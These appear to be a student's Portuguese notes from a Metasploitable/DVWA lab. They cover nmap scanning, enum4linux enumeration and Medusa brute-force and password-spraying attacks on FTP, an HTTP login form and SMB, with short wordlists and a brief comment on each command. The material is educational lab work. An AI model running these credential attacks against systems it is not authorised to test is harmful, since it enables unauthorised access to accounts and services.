ip a 
-mostra o ip da maquina vistuarl do metasploitable

ping -c 3 (ip da maquina)
-testa a coneção das maquians


-etapa 01

nmap -sV -p 21,22,80,445,139 (ip da maquina)
-vai investigar as portas 21,22,80,445,139 que são comuns para FTP, SSH, HTTP e SMB

ftp (ip da maquina)
verifica se o serviço FTP está aberto

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
cria arquivos com possiveis nomes de usuarios

echo -e "123456\npassoword\nqwerty\nmsfadmin" > pass.txt
cria arquivos com possiveis senhas

medusa -h (ip da maquina) -U users.txt -P pass.txt -M ftp -t 6
informa a lista de senhas e de usuarios, informa que o serviço alvo é FTP e usa 6 treads simuntaneas para um ataque mais rapido


-etapa 02

medusa -h (ip da maquina) -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&passoword=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
informa a lista de senhas e de usuarios, informa que o serviço alvo é HTTP 
informa o caminho do site web
informa o corpo da requisição HTTP
informa qual a resposta de falha e usa 6 treads simuntaneas

medusa -M http -q
mostra todos os parametros que o modulo HTTP permite


-etapa 03

enum4linux -a (ip da maquina) | tee enum4_output.txt
vai ativar as tecnicas de enumeração e vai gravar a saida do comando em um arquivo txt

echo -e "user\nmsfadmin\nservice" > smb_users.txt
cria arquivos com possiveis nomes de usuarios

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
cria arquivos com possiveis senhas

medusa -h (ip da maquina) -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
utiliza o ip do alvo e as listas de usuarios e senhas. Utiliza um modulo exclusivo via SMB

smbclient -L //(ip da maquina) -U (user retornado)